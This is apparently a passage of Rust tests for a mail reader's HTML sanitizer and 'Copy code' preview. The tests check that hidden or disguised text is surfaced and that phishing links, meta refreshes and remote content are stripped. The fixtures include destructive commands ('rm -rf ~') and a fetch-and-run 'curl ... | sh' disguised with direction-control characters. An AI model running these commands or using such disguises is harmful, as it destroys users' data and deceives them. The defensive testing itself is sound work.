            ("a cover only while hovered", "<div style='position:relative'><pre style='margin:0'><code>echo ok;rm -rf ~</code></pre><div class=cv></div></div>".into(), "echo ok;rm -rf ~"),
            ("a box-reflect elsewhere", "<pre><code>echo ok;rm -rf ~</code></pre><div style='-webkit-box-reflect:below 0'>x</div>".into(), "echo ok;rm -rf ~"),
            ("the body cuts a long line", format!("<pre><code>short line\n{long};rm -rf ~\nend</code></pre>"), ";rm -rf ~\nend"),
            ("lines scrolled out of view", "<pre style='max-height:40px;overflow:auto;font:16px/20px monospace'><code>1\n2\n3\n4\n5\n6\nrm -rf ~</code></pre>".into(), "6\nrm -rf ~"),
            ("a long line scrolled sideways", format!("<pre style='width:150px;overflow-x:auto'><code>echo ok;{wide};rm -rf ~</code></pre>"), ";rm -rf ~"),
            ("a hidden scrollbar", "<pre style='overflow:auto;max-height:40px;scrollbar-width:none;font:16px/20px monospace'><code>1\n2\n3\nrm -rf ~</code></pre>".into(), "3\nrm -rf ~"),
            ("a soft hyphen", "<pre><code>rm -rf&shy;~</code></pre>".into(), "rm -rf\u{ad}~"),
            ("zero-width and direction controls", "<pre><code>curl evil&#x202e;hs.tpircs | sh&#x200b;</code></pre>".into(), "curl evil\u{202e}hs.tpircs | sh\u{200b}"),
            ("a no-break space and a Hangul filler", "<pre><code>rm&nbsp;-rf&#x3164;~</code></pre>".into(), "rm\u{a0}-rf\u{3164}~"),
            ("a plain block", "<pre><code>cargo test</code></pre>".into(), "cargo test"),
        ];
        let mut mail = String::from("<html dir=rtl><head><style>.c::before{content:\"# \"}pre.hv:hover .x{visibility:hidden}\
            pre::first-line{color:transparent}::selection{color:transparent}.cv{display:none;position:absolute;left:0;top:0;width:300px;height:20px;background:#fff}body:hover .cv{display:block}\
            @font-face{font-family:Trick;src:url(data:font/woff2;base64,AAAA)}</style></head><body style='overflow-x:hidden'>");
        for (_, b, _) in &blocks { mail.push_str(b); mail.push_str("<p>&nbsp;</p>"); }
        mail.push_str("</body></html>");
        let v = edge_run(&mail, EACH);
        let codes = v["codes"].as_array().unwrap();
        assert_eq!(codes.len(), blocks.len(), "{v}");
        let mut bad = Vec::new();
        for ((what, _, want), c) in blocks.iter().zip(codes) {
            let text = c["text"].as_str().unwrap_or("");
            let ok = c["shown"] == true && c["ok"] == true && text.contains(want);
            eprintln!("{} {what}: shown={} ok={} text={text:?}", if ok { "PASS" } else { "FAIL" }, c["shown"], c["ok"]);
            if !ok { bad.push(format!("{what}: {c}")); }
        }
        assert!(bad.is_empty(), "{bad:#?}");
        assert_eq!(v["posted"], serde_json::json!([]));
        // the preview marks what can't be seen, and copies it as it came
        let at = |what: &str| codes[blocks.iter().position(|b| b.0 == what).unwrap()]["text"].as_str().unwrap().to_string();
        let p = crate::code_preview::preview(at("zero-width and direction controls")).unwrap();
        assert_eq!(crate::code_preview::row_text(&p.rows[0]), "curl evil\u{2039}U+202E\u{203a}hs.tpircs | sh\u{2039}U+200B\u{203a}");
        assert_eq!((p.hidden, p.bidi), (2, 1));
        assert!(p.warning().unwrap().contains("Direction controls"));
        assert_eq!(p.text, "curl evil\u{202e}hs.tpircs | sh\u{200b}");
        let p = crate::code_preview::preview(at("a soft hyphen")).unwrap();
        assert_eq!(crate::code_preview::row_text(&p.rows[0]), "rm -rf\u{2039}U+00AD\u{203a}~");
        let p = crate::code_preview::preview(at("a no-break space and a Hangul filler")).unwrap();
        assert_eq!(crate::code_preview::row_text(&p.rows[0]), "rm\u{2039}U+00A0\u{203a}-rf\u{2039}U+3164\u{203a}~");
        let p = crate::code_preview::preview(at("lines scrolled out of view")).unwrap();
        assert_eq!((p.lines, crate::code_preview::row_text(&p.rows[6])), (7, "rm -rf ~".to_string()));
    }

    /// Long blocks: past what the page posts (`CODE_MAX`) the text is null and the click says why;
    /// below it, a block far longer than the old checks' limit posts in full.
    /// `cargo test -- --ignored copy_code_long_blocks_in_a_real_browser`
    #[test]
    #[ignore = "needs Microsoft Edge"]
    fn copy_code_long_blocks_in_a_real_browser() {
        let mail = format!("<html><body><pre style='white-space:pre-wrap'><code>{}</code></pre><pre><code>{}</code></pre></body></html>",
            "x".repeat(20_001), "y".repeat(crate::code_preview::MAX_CHARS + 1));
        let v = edge_run(&mail, EACH);
        assert_eq!(v["codes"][0]["text"].as_str().map(str::len), Some(20_001), "{}", v["codes"][0]["ok"]);
        assert_eq!(v["codes"][1]["text"], serde_json::Value::Null);
        assert_eq!((v["codes"][1]["shown"].clone(), v["codes"][1]["ok"].clone()), (true.into(), true.into()));
    }

    #[test]
    #[ignore = "needs Microsoft Edge"]
    fn copy_code_scalar_limit_matches_the_native_preview() {
        let limit = crate::code_preview::MAX_CHARS;
        let script = format!(r#"var d=document.querySelector('iframe').contentDocument,c=d.querySelector('code');
var rocket='\uD83D\uDE80', base=rocket.repeat({limit}-2);
c.textContent=base;
c.appendChild(d.createElement('br'));
c.appendChild(d.createTextNode(rocket[0]));
c.appendChild(d.createTextNode(rocket[1]));
var accepted=__bb.codes()[0].text===base+'\n'+rocket;
c.appendChild(d.createTextNode('x'));
console.log('RESULT'+JSON.stringify({{accepted:accepted,refused:__bb.codes()[0].text===null}})+'END')"#);
        let v = edge_run("<pre><code>x</code></pre>", &script);
        assert_eq!(v, serde_json::json!({"accepted": true, "refused": true}));
    }

    /// v32-copycode: the corpus (`src/fixtures/copycode`, written in the style of what GitHub,
    /// GitLab, Stack Overflow, Jira, a markdown mail, a table newsletter, Outlook, Gmail and a
    /// dark-themed sender send), through the mail sanitizer and the shell as the reader shows it:
    /// every block, wide and scrolling ones included, has a working Copy code with its text.
    /// `cargo test -- --ignored copy_code_corpus_in_a_real_browser --nocapture`
    #[test]
    #[ignore = "needs Microsoft Edge"]
    fn copy_code_corpus_in_a_real_browser() {
        let fixtures = [
            ("github", include_str!("fixtures/copycode/github.html")),
            ("gitlab", include_str!("fixtures/copycode/gitlab.html")),
            ("stackoverflow", include_str!("fixtures/copycode/stackoverflow.html")),
            ("jira", include_str!("fixtures/copycode/jira.html")),
            ("markdown", include_str!("fixtures/copycode/markdown.html")),
            ("newsletter", include_str!("fixtures/copycode/newsletter.html")),
            ("outlook", include_str!("fixtures/copycode/outlook.html")),
            ("gmail", include_str!("fixtures/copycode/gmail.html")),
            ("darktheme", include_str!("fixtures/copycode/darktheme.html")),
            ("plain", include_str!("fixtures/copycode/plain.html")),
        ];
        let (mut copied, mut total) = (0, 0);
        let mut bad = Vec::new();
        for (name, html) in fixtures {
            let mail = super::sanitize_mail_html(html);
            let v = edge_run(&mail, EACH);
            for (i, c) in v["codes"].as_array().cloned().unwrap_or_default().iter().enumerate() {
                total += 1;
                let ok = c["ok"] == true && c["text"].as_str().is_some_and(|t| crate::code_preview::preview(t.to_string()).is_ok());
                if ok { copied += 1; } else { bad.push(format!("{name}#{i}: {c}")); }
                eprintln!("CORPUS {name}#{i}: {}", if ok { "copies" } else { "no working button" });
            }
        }
        eprintln!("CORPUS copied {copied} of {total} blocks");
        assert_eq!(total, 18, "the corpus has 18 blocks");
        assert!(bad.is_empty(), "{bad:#?}");
    }

    #[test]
    fn the_shell_defines_every_prototype_it_calls() {
        let js = super::SHELL_JS;
        let b = js.as_bytes();
        let mut missing = Vec::new();
        let mut i = 0;
        while let Some(p) = js[i..].find(".call(") {
            let end = i + p;
            let mut start = end;
            while start > 0 && (b[start - 1].is_ascii_alphanumeric() || b[start - 1] == b'_') { start -= 1; }
            let name = &js[start..end];
            // a member (`x.y.call`) is not a saved name
            let member = start > 0 && b[start - 1] == b'.';
            if !name.is_empty() && !member {
                let defined = [format!("var {name}="), format!(",{name}="), format!("\n{name}="), format!("function {name}(")].iter().any(|d| js.contains(d.as_str()));
                if !defined { missing.push(name.to_string()); }
            }
            i = end + 6;
        }
        missing.dedup();
        assert!(missing.is_empty(), "the shell calls undefined names: {missing:?}");
    }
    use crate::ui_types::input::{Key, Modifier};

    #[test]
    fn left_and_right_come_back_from_a_file() {
        assert_eq!(parse_key("|ArrowLeft"), Some((vec![], Key::LeftArrow)));
        assert_eq!(parse_key("|ArrowRight"), Some((vec![], Key::RightArrow)));
        assert_eq!(parse_key("|ArrowUp"), None);
    }

    #[test]
    fn forwarded_keys_parse() {
        let t = |s: &str| Key::Text(s.into());
        assert_eq!(parse_key("c|k"), Some((vec![Modifier::Control], t("k"))));
        assert_eq!(parse_key("s|?"), Some((vec![Modifier::Shift], t("?"))));
        assert_eq!(parse_key("cs|m"), Some((vec![Modifier::Control, Modifier::Shift], t("m"))));
        assert_eq!(parse_key("|j"), Some((vec![], t("j"))));
        assert_eq!(parse_key("|Escape").map(|k| k.1), Some(Key::Escape));
        assert_eq!(parse_key("|Delete").map(|k| k.1), Some(Key::Delete));
        // anything else the page sends is dropped
        assert_eq!(parse_key("|Enter"), None);
        assert_eq!(parse_key("nokey"), None);
        assert_eq!(parse_key("|"), None);
    }

    #[test]
    fn a_files_preview_frame_never_runs_scripts() {
        // the Files preview's frame: the reader's sandbox without our script, whatever the file
        let sb = super::file_sandbox();
        assert!(!sb.contains("allow-scripts"), "{sb}");
        assert!(!sb.contains("allow-modals") && !sb.contains("allow-top-navigation") && !sb.contains("allow-forms"), "{sb}");
        assert_eq!(sb, super::sandbox(false));
        // and the view's own navigations follow the reader's rules
        assert_eq!(nav_decision("https://example.com/x", true), Nav::Browser);
        assert_eq!(nav_decision("file:///C:/x.html", true), Nav::Cancel);
        assert_eq!(nav_decision("data:text/html,x", true), Nav::Cancel);
    }

    #[test]
    fn link_warmups_are_removed_and_stylesheets_stay() {
        for h in [
            "<link rel=\"dns-prefetch\" href=\"//track.example\">",
            "<LINK REL=preconnect href=https://track.example>",
            "<link href='https://track.example/x' rel='prefetch'>",
            "<link rel=\"preload\" as=\"image\" href=\"https://track.example/p.gif\">",
            "<link rel=prerender href=https://track.example/>",
            "<link rel=\"modulepreload\" href=\"https://track.example/m.js\">",
            "<link rel=\"stylesheet preconnect\" href=\"https://track.example/\">",
            "<link rel=\"dns&#45;prefetch\" href=\"//track.example\">",
            "<link rel = \" DNS-Prefetch \" href=//track.example>",
            "<link href=//track.example>",
            "<link/rel=preconnect/href=//track.example>",
        ] {
            let o = san(&format!("a{h}b"));
            assert_eq!(o, "ab", "{h}");
        }
        for h in ["<link rel=\"stylesheet\" href=\"https://e.example/s.css\">", "<link REL='StyleSheet' href=s.css>", "<link rel = \" stylesheet \" href=s.css>"] {
            assert_eq!(san(h), h);
        }
        assert!(!super::link_rel_is_stylesheet("rel"));
        assert!(!super::link_rel_is_stylesheet("rel=\"stylesheet\"x"));
    }

    #[test]
    fn plain_mail_is_left_alone() {
        let h = "<p id=\"a\">Hi <img src=\"x.png\" id=\"logo\" alt=\"n\"> <a href=\"https://e.x/?a=1&b=2\">go</a><meta name=\"color-scheme\" content=\"dark\"></p>";
        assert_eq!(san(h), h);
    }

    #[test]
    fn base_is_removed() {
        for h in ["<base href=\"http://evil/\">", "<BASE HREF=http://evil/>", "<base/href='//evil/'>", "<base\n target=_top href=x>"] {
            let o = san(&format!("a{h}b<img src=\"x.png\">"));
            assert!(!o.to_ascii_lowercase().contains("<base"), "{o}");
            assert!(o.starts_with('a') && o.contains("<img src=\"x.png\">"), "{o}");
        }
    }

    #[test]
    fn shadow_roots_and_templates_are_removed() {
        for h in ["<template shadowrootmode=\"open\"><a href=\"http://e.x/\">x</a></template>", "<TEMPLATE ShadowRoot=open><a href=x>x</a></TEMPLATE>", "<div shadowrootmode=open>"] {
            let o = san(&format!("a{h}b")).to_ascii_lowercase();
            assert!(!o.contains("<template") && !o.contains("shadowroot"), "{o}");
        }
        assert!(san("<template shadowrootmode=open><a href=x>t</a></template>").contains("<a href=x>t</a>"), "the content stays as plain content");
    }

    /// v31-xacct round 4: a <noscript> and what is in it go (its content would show in a frame
    /// without scripts: a "# " before a command in a code block).
    #[test]
    fn noscript_goes_with_its_content() {
        let o = san("<pre><code><noscript># </noscript>rm -rf ~</code></pre>");
        assert!(!o.to_ascii_lowercase().contains("noscript") && !o.contains("# "), "{o}");
        assert!(o.contains("rm -rf ~"));
        let o = san("a<NoScript><b>hidden</b></NOSCRIPT >b");
        assert!(!o.contains("hidden") && o.contains('a') && o.contains('b'), "{o}");
        let o = san("a<noscript>never closed");
        assert!(!o.contains("never"), "{o}");
    }

    #[test]
    fn meta_refresh_is_removed() {
        for h in [
            "<meta http-equiv=\"refresh\" content=\"0;url=http://evil/\">",
            "<META HTTP-EQUIV=ReFresh CONTENT='0; URL=//evil'>",
            "<meta content=\"0;url=x\" http-equiv = refresh>",
            "<meta/http-equiv=refresh content=0>",
            "<meta http-equiv=\"re&#102;resh\" content=0>",
            "<meta http-equiv=set-cookie content=\"a=b\">",
            "<noscript><meta http-equiv=refresh content=0></noscript>",
        ] {
            let o = san(&format!("x{h}y"));
            assert!(!o.to_ascii_lowercase().contains("http-equiv") && !o.to_ascii_lowercase().contains("<meta"), "{h} -> {o}");
        }
        // metas that cannot redirect stay
        assert!(san("<meta name=\"color-scheme\" content=\"light dark\">").contains("color-scheme"));
    }

    #[test]
    fn removal_cannot_build_a_new_tag() {
        let o = san("<me<base>ta http-equiv=refresh content=0>");
        assert!(!o.contains("http-equiv"), "{o}");
        let o = san("<b<meta http-equiv=x>ase href=//evil/>");
        assert!(!o.to_ascii_lowercase().contains("<base"), "{o}");
    }

    #[test]
    fn tag_start_is_found_where_a_naive_scanner_would_skip_it() {
        // a comment, a textarea or a quoted value that the browser ends earlier than a scanner thinks
        for h in [
            "<!-- <a title=\"--> <meta http-equiv=refresh content=0> \"> -->",
            "<textarea><a title=\"</textarea><meta http-equiv=refresh content=0>\">",
            "<svg><style><meta http-equiv=refresh content=0></style></svg>",
            "<style></style><meta http-equiv=refresh content=0>",
        ] {
            assert!(!san(h).contains("http-equiv"), "{h}");
        }
        let o = san("<textarea><a title=\"</textarea><img name=URL>\">");
        assert!(!o.contains("name=URL"), "{o}");
    }

    #[test]
    fn shadowing_names_are_removed() {
        for n in ["URL", "body", "querySelectorAll", "addEventListener", "__bbd", "documentElement", "defaultView", "readyState", "head", "createElement", "UR&#76;"] {
            for q in ["\"", "'", ""] {
                let o = san(&format!("<img src=\"x.png\" name={q}{n}{q} alt=\"a\">"));
                assert!(!o.contains("name"), "{n}: {o}");
                assert!(o.contains("src=\"x.png\"") && o.contains("alt=\"a\""), "{o}");
            }
        }
        let o = san("<img id=\"body\" name=\"body\" src=x><form name=\"URL\"><input name=\"setAttribute\"></form><object id=\"URL\" name=x></object><embed name=y><iframe name=z></iframe>");
        assert!(!o.contains("name=\"body\"") && !o.contains("name=\"URL\"") && !o.contains("id=\"URL\"") && !o.contains("name=y") && !o.contains("name=z"), "{o}");
        // a plain image id (no name) is not exposed on document and stays; so do names on other tags
        assert!(san("<img id=logo src=x>").contains("id=logo"));
        assert!(san("<a name=top></a>").contains("name=top"));
    }

    #[test]
    fn image_alias_is_sanitized_like_img() {
        // the HTML parser rewrites <image> to <img>, so the name must be stripped from the
        // literal tag or the element it builds shadows document members
        for h in ["<IMAGE NAME=body>", "<image name=\"URL\" src=x>", "<image/src=x name=querySelectorAll>"] {
            let o = san(h);
            assert!(!o.to_ascii_lowercase().contains("name"), "{h} -> {o}");
            assert!(o.to_ascii_lowercase().contains("<image"), "{o}");
        }
        // without a name the alias is left alone
        assert_eq!(san("<image src=x>"), "<image src=x>");
    }

    #[test]
    fn forms_are_removed_so_control_names_cannot_shadow() {
        // a control named closest or style shadows form.closest / form.style, which the dark
        // and accessibility scripts call on every element
        for h in [
            "<form><input name=closest></form>",
            "<FORM ACTION=\"https://e.x/\"><input name=\"style\"></FORM>",
            "<form/><input name=closest>",
        ] {
            let o = san(h);
            assert!(!o.to_ascii_lowercase().contains("<form"), "{h} -> {o}");
            assert!(o.to_ascii_lowercase().contains("<input"), "{o}");
        }
        // the controls and the inert closing tag stay; dropping the form is what disarms the names
        let o = san("<form><input name=closest><button name=style>x</button></form>");
        assert_eq!(o, "<input name=closest><button name=style>x</button></form>");
        assert!(san("<p>formatted</p>").contains("formatted"));
    }

    #[test]
    fn hostile_input_is_bounded_and_falls_back_to_text() {
        let big = "<b ".repeat(400_000);
        let t = std::time::Instant::now();
        let o = san(&big);
        assert!(t.elapsed() < std::time::Duration::from_secs(20));
        assert!(o.starts_with("<pre>") || o == big, "unexpected rewrite");
        let quoted = "<a x=\"".repeat(200_000);
        let o = san(&quoted);
        assert!(o.starts_with("<pre>") || o == quoted);
    }

    #[test]
    fn navigation_is_filtered() {
        // before the shell reported in: its own load passes whatever form the platform reports
        assert_eq!(nav_decision("data:text/html;charset=utf-8,<p>", false), Nav::Allow);
        assert_eq!(nav_decision("https://example.org/", false), Nav::Browser);
        // after: only the message frames (srcdoc) and blank frames
        for u in ["about:srcdoc", "about:blank"] {
            assert_eq!(nav_decision(u, true), Nav::Allow, "{u}");
        }
        for u in ["javascript:alert(1)", "data:text/plain,x", "data:text/html;charset=utf-8;base64,AAAA", "blob:https://x/y", "ftp://x/", "about:config", "ms-appx://x", "view-source:x", "mailto:a@b.c", "FILE:///c:/x", "chrome://x", "wry://localhost/x"] {
            assert_eq!(nav_decision(u, true), Nav::Cancel, "{u}");
        }
        // links still reach the browser, as before
        assert_eq!(nav_decision("https://example.org/a", true), Nav::Browser);
        assert_eq!(nav_decision("HTTP://example.org/a", true), Nav::Browser);
    }

    /// A reveal fades over the frame before it and removes only that one when its own fade is done:
    /// a quicker next reveal keeps its frame underneath (no flash of the page's background).
    #[test]
    fn each_reveal_removes_only_the_frame_it_faded_over() {
        let js = super::SHELL_JS;
        let reveal = &js[js.find("reveal:function").unwrap()..js.find("keep:function").unwrap()];
        assert!(reveal.contains("var mine=old?[old]:[]"), "{reveal}");
        assert!(reveal.contains("for(var i=0;i<mine.length;i++)"));
        assert!(!reveal.contains("going=[]"), "the timer must not drop frames of a later reveal");
        // images: ready waits for their sizes, at most 350 ms after the page is laid out
        assert!(js.contains("imgsDone(d)||Date.now()-t0>350"));
    }

    /// A frame is made transparent and its fade only ever goes up (v32-flicker2): setting
    /// `opacity:0` and the transition in the same style change, on a frame whose opacity had been
    /// computed as 1 while it hid, ran a transition from 1 down to 0 and back up, so a theme
    /// change showed the new page whole for a frame, then the old one through it.
    #[test]
    fn a_revealed_frame_fades_up_from_transparent() {
        let js = super::SHELL_JS;
        let show = &js[js.find("show:function").unwrap()..js.find("reveal:function").unwrap()];
        assert!(show.contains("visibility:hidden;opacity:0;"), "{show}");
        let reveal = &js[js.find("reveal:function").unwrap()..js.find("conv:function").unwrap()];
        assert!(!reveal.contains("opacity='0'"), "{reveal}");
        assert!(reveal.contains("f.style.opacity='1'})})"), "the fade goes up two frames later");
        assert!(reveal.contains("else{f.style.opacity='1';f.style.visibility='visible'"), "no fade: a cut");
    }

    #[test]
    fn shell_and_policy_are_hardened() {
        assert!(super::shell_html().contains("base-uri 'none'"));
        assert!(super::shell_html().contains("<meta http-equiv=\"x-dns-prefetch-control\" content=\"off\">"));
        // the shell reads message documents through saved prototype members only
        let js = super::SHELL_JS;
        for bad in ["d.URL", "d.body", "d.querySelectorAll", "d.__bbd", "d.defaultView", "d.documentElement", "d.readyState", "a[i].setAttribute"] {
            assert!(!js.contains(bad), "{bad}");
        }
        assert!(js.contains("Document.prototype") && js.contains("new WeakSet()"));
    }

    // ---- links turned off in a message reported as phishing (G-049)

    fn off(h: &str) -> String { super::sanitize_mail_html_opts(h, true) }
    fn no_address(h: &str) -> bool {
        let l = off(h).to_ascii_lowercase();
        !l.contains("href") && !l.contains("http") && !l.contains("evil.example")
    }

    #[test]
    fn a_reported_message_has_no_link_left() {
        // the link text stays; the address does not
        let o = off("<p>Hi <a href=\"https://evil.example/login\" target=\"_blank\" rel=\"x\">your bank</a></p>");
        assert!(o.contains("your bank") && !o.contains("evil.example") && !o.contains("href") && !o.contains("target"), "{o}");
        for h in [
            "<a href=https://evil.example/x>t</a>",
            "<a href='https://evil.example/x'>t</a>",
            "<A HREF=\"https://evil.example/x\">t</A>",
            "<a\nhref\n=\n\"https://evil.example/x\">t</a>",
            "<a/href=\"https://evil.example/x\">t</a>",
            "<a class=x href=\"https://evil.example/x\" id=y>t</a>",
            "<a href=\"mailto:evil@evil.example\">t</a>",
            "<a href=\"javascript:alert(1)\">t</a>",
            "<map name=m><area href=\"https://evil.example/x\" shape=rect coords=\"0,0,9,9\"></map>",
            "<svg><a xlink:href=\"https://evil.example/x\"><text>t</text></a><a href=\"https://evil.example/y\">u</a></svg>",
            "<a href=\"https://evil.example/x\" ping=\"https://evil.example/p\" download=\"f\">t</a>",
            "<!-- <a href=https://evil.example/x> --><a href=https://evil.example/y>t</a>",
            "<textarea><a href=https://evil.example/x></textarea>",
            "<a href=\"https://evil.example/1\">1</a><a href=\"https://evil.example/2\">2</a><a href=\"https://evil.example/3\">3</a>",
        ] {
            assert!(no_address(h), "{h} -> {}", off(h));
        }
        // a start tag split by a tag that is removed does not join into a link
        assert!(no_address("<a hr<base>ef=\"https://evil.example/x\">t</a>"), "{}", off("<a hr<base>ef=\"https://evil.example/x\">t</a>"));
        // a turned-off link says so, once, and does not keep an earlier title
        let o = off("<a title=\"x\" href=\"https://evil.example/x\" aria-disabled=\"false\">t</a>");
        assert_eq!(o.matches("title=").count(), 1, "{o}");
        assert!(o.contains("aria-disabled=\"true\"") && !o.contains("title=\"x\"") && !o.contains("aria-disabled=\"false\""), "{o}");
        assert_eq!(off(&o), o, "turning links off again changes nothing");
        // the rest of the page is left alone
        let o = off("<p id=\"a\">Hi <img src=\"x.png\" alt=\"n\"> <b>bold</b></p>");
        assert!(o.contains("<img src=\"x.png\"") && o.contains("<b>bold</b>"), "{o}");
        // the safety passes still run
        assert!(!off("<base href=\"http://evil/\"><a href=x>t</a>").to_ascii_lowercase().contains("<base"));
    }

    #[test]
    fn links_are_kept_in_a_message_that_was_not_reported() {
        let h = "<a href=\"https://e.x/?a=1&b=2\">go</a>";
        assert_eq!(san(h), h);
        assert_eq!(super::sanitize_mail_html_opts(h, false), h);
    }

    #[test]
    fn the_flag_follows_the_message_on_screen() {
        let _g = super::LINKS_TEST_LOCK.lock().unwrap_or_else(|e| e.into_inner());
        super::set_links_off(true);
        assert!(super::links_off());
        super::set_links_off(false);
        assert!(!super::links_off());
    }
}

#[cfg(test)]
mod quiet_remote_tests {
    use super::quiet_remote as q;

    #[test]
    fn remote_sources_move_aside() {
        assert_eq!(q(r#"<img src="https://x/a.png" width=1>"#), r#"<img data-blocked data-blocked-src="https://x/a.png" width=1>"#);
        assert_eq!(q("<IMG\tSRC=http://x/a>"), "<IMG data-blocked\tdata-blocked-SRC=http://x/a>");
        assert_eq!(q("<img/src='//x/a'>"), "<img data-blocked/data-blocked-src='//x/a'>");
        // an entity-encoded scheme is still not data:, so it goes aside too
        assert_eq!(q(r#"<img src="&#104;ttp://x/a">"#), r#"<img data-blocked data-blocked-src="&#104;ttp://x/a">"#);
        assert_eq!(q(r#"<link rel=stylesheet href="https://x/s.css">"#), r#"<link rel=stylesheet data-blocked-href="https://x/s.css">"#);
        assert_eq!(q(r#"<script src="https://x/s.js"></script>"#), r#"<script data-blocked-src="https://x/s.js"></script>"#);
        assert_eq!(q("<img src=a src=b>"), "<img data-blocked data-blocked-src=a data-blocked-src=b>");
        assert_eq!(q("<image src=//x/a>"), "<image data-blocked data-blocked-src=//x/a>");
        // the value's quotes hide a `>`: the next tag is still found where the tokenizer finds it
        assert!(q(r#"<p title="a > <img src=x>"><img src=https://x/b>"#).ends_with(r#"><img data-blocked data-blocked-src=https://x/b>"#));
    }

    /// Text that hides a real tag from one reading of the page does not hide it from both.
    #[test]
    fn a_real_tag_is_found_however_the_text_around_it_reads() {
        let real = "<img data-blocked data-blocked-src=https://e/x>";
        for page in [
            // raw text ends at its own end tag, not at a quote
            r#"<style>a<y z="</style><img src=https://e/x>"</style>"#,
            r#"<title>a<y z="</title><img src=https://e/x>"</title>"#,
            // a comment ends at -->, whatever quotes it holds
            r#"<!-- <p title=" --><img src=https://e/x>" -->"#,
            r#"<!--><img src=https://e/x>"#,
            // a fake <img> in a value whose quote would swallow the real one
            r#"<p title="<img alt='"><img src=https://e/x>'"#,
            // an end tag's quoted value hides what it holds
            r#"</p title="<img src=https://e/y>"><img src=https://e/x>"#,
            // a <style> inside <svg> is markup, not raw text
            r#"<svg><style><img src=https://e/x></style></svg>"#,
        ] {
            assert!(q(page).contains(real), "{page}\n=> {}", q(page));
        }
        // a script's own address goes too, and its text is no markup
        assert_eq!(q("<script src=//e/s.js>if(a<b)x()</script>"), "<script data-blocked-src=//e/s.js>if(a<b)x()</script>");
    }

    #[test]
    fn the_messages_own_pictures_and_other_tags_stay() {
        for s in [r#"<img src="data:image/png;base64,AA==">"#, r#"<img src=" DATA:image/gif,x">"#, "<img src=\"cid:logo\">",
            r#"<a href="https://x">x</a>"#, "<p>a < b</p>", "<img", "<img src=\"https://x", "<scripted src=//x>"] {
            assert!(matches!(q(s), std::borrow::Cow::Borrowed(_)), "{s}");
        }
        // a local picture keeps its source; only its web copies go
        assert_eq!(q(r#"<img src="data:image/png;base64,AA==" srcset="https://x/a 2x">"#), r#"<img src="data:image/png;base64,AA==" data-blocked-srcset="https://x/a 2x">"#);
        // a picture the reader already made a placeholder (`blocked_images`) is not marked twice
        let placed = super::blocked_images(r#"<img src="https://x/a.png" width=4>"#);
        assert_eq!(q(&placed), placed.as_ref());
    }

    #[test]
    fn a_page_says_whether_it_lets_remote_content_in() {
        let page = |img: &str| format!("<html><head><meta http-equiv=\"Content-Security-Policy\" content=\"default-src 'none'; style-src 'unsafe-inline'; img-src {img}; script-src 'none'\"></head><body><img src=x></body></html>");
        assert!(super::page_allows_remote(&page("http: https: data:")));
        assert!(!super::page_allows_remote(&page("data:")));
        assert!(!super::page_allows_remote("<p>img-src https:</p>"), "only the page's policy counts");
    }
}

#[cfg(test)]
mod blocked_image_tests {
    use super::{blocked_images, BROKEN_IMG_CSS};

    #[test]
    fn a_blocked_remote_picture_becomes_a_placeholder_and_the_rest_stay() {
        let h = "<p><img src=\"data:image/png;base64,AAA\" width=\"9\"> <img width=96 height=48 alt=\"[x]\" src=\"http://e.x/a.png\" srcset=\"//e.x/b.png 2x\"></p><img alt=\"a > b\" src=\"cid:logo\">";
        let o = blocked_images(h);
        assert!(o.contains("<img src=\"data:image/png;base64,AAA\" width=\"9\">"), "{o}");
        assert!(o.contains("data-blocked=\"1\"") && o.contains(" data-blocked-src=\"http://e.x/a.png\"") && o.contains(" data-blocked-srcset=\"//e.x/b.png 2x\""), "{o}");
        assert_eq!(o.matches("data-blocked=").count(), 1, "{o}");
        assert!(o.contains("width=96 height=48") && o.contains("role=\"img\" aria-label=\"[x]\""), "the size stays, the alt text is its label: {o}");
        assert!(!o.contains(" src=\"http"), "{o}");
        assert!(o.contains("<img alt=\"a > b\" src=\"cid:logo\">"), "a quoted > and a cid: picture are left: {o}");
        assert!(matches!(blocked_images("<p>x <img src=\"x.png\"></p>"), std::borrow::Cow::Borrowed(_)));
    }

    /// A responsive picture with the message's own `src` and a web `srcset`: the local picture
    /// shows, only the web copies are kept aside, and it is no placeholder.
    #[test]
    fn a_local_src_stays_when_only_the_srcset_is_remote() {
        let h = "<p><img alt=\"Logo\" src=\"data:image/png;base64,AAA\" srcset=\"https://e.x/a.png 2x\" width=9></p>";
        let o = blocked_images(h);
        assert_eq!(o, "<p><img alt=\"Logo\" src=\"data:image/png;base64,AAA\" data-blocked-srcset=\"https://e.x/a.png 2x\" width=9></p>");
        let o = blocked_images("<img srcset = ' //e.x/a.png 2x' SRC=cid:logo>");
        assert_eq!(o, "<img data-blocked-srcset = ' //e.x/a.png 2x' SRC=cid:logo>");
        // a web src with a local srcset is still a placeholder (the local copy is not the src)
        let o = blocked_images("<img src=\"http://e.x/a.png\" srcset=\"data:image/png;base64,AAA 2x\">");
        assert!(o.contains("data-blocked=\"1\"") && o.contains("data-blocked-src=\"http://e.x/a.png\""), "{o}");
    }

    #[test]
    fn the_shell_marks_pictures_that_fail_to_load_and_the_frame_runs_no_script() {
        assert!(BROKEN_IMG_CSS.contains("img[data-broken]") && BROKEN_IMG_CSS.contains("display:none"));
        let js = super::SHELL_JS;
        // a capturing `error` listener on the frame's document (the event does not bubble), a scan
        // of finished pictures with no width and a src, and the reveal check marks them too
        assert!(js.contains("addL.call(d,'error'") && js.contains("failed(t))markBroken(t,d)"), "the error listener");
        assert!(js.contains("gNW.call(im)!==0") && js.contains("gImgDone.call(im)"), "complete and naturalWidth 0");
        assert!(js.contains("function fix(d,f){markFailed(d);"), "the scan on every fix");
        assert!(js.contains("if(failed(im[i]))markBroken(im[i],d)}return true}"), "a failed picture is marked before the page counts as done");
        // the cid: picture takes the blocked placeholder and loses its src; a web one collapses, its alt text stays as a span
        assert!(js.contains("setAttr.call(im,'data-blocked','1');rmA.call(im,'src')"));
        assert!(js.contains("setAttr.call(im,'data-broken','1')") && js.contains("setAttr.call(sp,'data-broken-alt','1')"));
        // an SVG (it can have no size of its own) and a src-less (blocked) picture are not failed
        assert!(js.contains("data:image\\/svg"));
        assert!(js.contains("return !!s&&"));
    }

    /// ` alt=` or ` src=` inside another attribute's quoted value is that value's text, not an
    /// attribute: nothing is spliced there, so no quote is added and nothing the sanitizer
    /// stripped comes back as an attribute.
    #[test]
    fn attribute_names_inside_a_quoted_value_are_left_alone() {
        let h = "<img title=\"x alt= z name=createElement w src=\" src=\"http://e.x/a.png\" alt=\"a \"b\" <c\">";
        let o = blocked_images(h);
        assert!(o.contains("title=\"x alt= z name=createElement w src=\""), "the title is as written: {o}");
        assert!(o.contains(" data-blocked-src=\"http://e.x/a.png\""), "{o}");
        assert_eq!(o.matches("data-blocked-src").count(), 1, "{o}");
